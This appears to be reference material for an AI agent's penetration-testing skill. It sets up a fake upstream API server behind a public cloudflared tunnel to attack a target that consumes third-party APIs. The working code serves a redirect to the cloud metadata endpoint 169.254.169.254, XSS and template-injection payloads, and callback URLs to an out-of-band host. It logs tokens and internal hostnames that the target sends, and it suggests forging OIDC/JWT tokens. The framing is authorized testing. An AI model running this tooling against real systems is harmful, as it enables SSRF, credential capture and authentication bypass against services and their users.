# unsafe_api_consumption: fake upstream

Reference material for the `unsafe_api_consumption` skill, moved out of SKILL.md unchanged.

## Standing up a fake upstream in the sandbox

Run a small server you fully control and expose it with a public HTTPS URL so the target (which is not on your network) can reach it.

```bash
mkdir -p /workspace/pocs/upstream && cd /workspace/pocs/upstream
cat > up.py <<'PY'
import json, sys
from http.server import BaseHTTPRequestHandler, HTTPServer
LOG = open('/workspace/pocs/upstream/hits.log', 'a', buffering=1)
class H(BaseHTTPRequestHandler):
    def _log(self):
        n = int(self.headers.get('Content-Length') or 0)
        body = self.rfile.read(n).decode('utf-8', 'replace') if n else ''
        LOG.write(f"{self.command} {self.path}\n{self.headers}\n{body}\n---\n")
        return body
    def _send(self, code, obj=None, headers=None, raw=None):
        data = raw if raw is not None else json.dumps(obj).encode()
        self.send_response(code)
        for k, v in (headers or {}).items(): self.send_header(k, v)
        if raw is None: self.send_header('Content-Type', 'application/json')
        self.send_header('Content-Length', str(len(data)))
        self.end_headers(); self.wfile.write(data)
    def do_GET(self):
        self._log()
        if self.path.startswith('/redir'):
            return self._send(302, {}, {'Location': 'http://169.254.169.254/latest/meta-data/'})
        if self.path.startswith('/.well-known/openid-configuration'):
            base = f"https://{self.headers['Host']}"
            return self._send(200, {"issuer": base, "authorization_endpoint": base+"/auth",
                "token_endpoint": base+"/token", "userinfo_endpoint": base+"/userinfo",
                "jwks_uri": base+"/jwks"})
        if self.path.startswith('/item'):
            return self._send(200, {"id": 1, "name": "\"><img src=x onerror=alert(document.domain)>",
                "title": "{{7*7}}${7*7}", "avatar_url": "http://OAST_HOST/avatar.png",
                "attachments": [{"url": "http://OAST_HOST/att"}], "next": "http://OAST_HOST/next"})
        if self.path.startswith('/page.html'):
            html = b'<html><head><title>{{7*7}}</title><meta property="og:image" content="http://OAST_HOST/og"><meta property="og:title" content="<img src=x onerror=alert(1)>"></head></html>'
            return self._send(200, raw=html, headers={'Content-Type': 'text/html'})
        self._send(200, {"ok": True})
    do_POST = do_PUT = do_GET
HTTPServer(('0.0.0.0', int(sys.argv[1])), H).serve_forever()
PY
python3 up.py 8099 &
cloudflared tunnel --url http://localhost:8099 --no-autoupdate   # prints https://<random>.trycloudflare.com
```

- Give the printed `https://<random>.trycloudflare.com` to the target's import/integration/provider field. Read `hits.log` for exactly what the target sends (headers with tokens, internal hostnames, User-Agent and egress IPs).
- Edit `up.py` per test: serve a different body for the same path. A static git remote for importers: `git init --bare` and serve with `python3 -m http.server` (dumb HTTP protocol, run `git update-server-info` first) or `git daemon --export-all --base-path=/workspace/pocs/upstream/repos`. For SMTP/IMAP/FTP clients use a tiny socket server that replies with hostile protocol lines.
- For TLS validation checks, `cloudflared` presents a valid cert. To test "accepts any cert", run a self-signed HTTPS listener on a port reachable by the target (or use a tunnel that exposes TCP) and see if the target still connects.
- For OAuth/OIDC providers, also serve `/jwks` with a key you generate (`python -c "import jwt"`; `jwt_tool` exists in the sandbox), then mint tokens with the claims you want and check whether the target accepts them (`authentication_jwt`).
- Stop it with `pkill cloudflared; pkill -f up.py` when finished and do not leave public tunnels open.
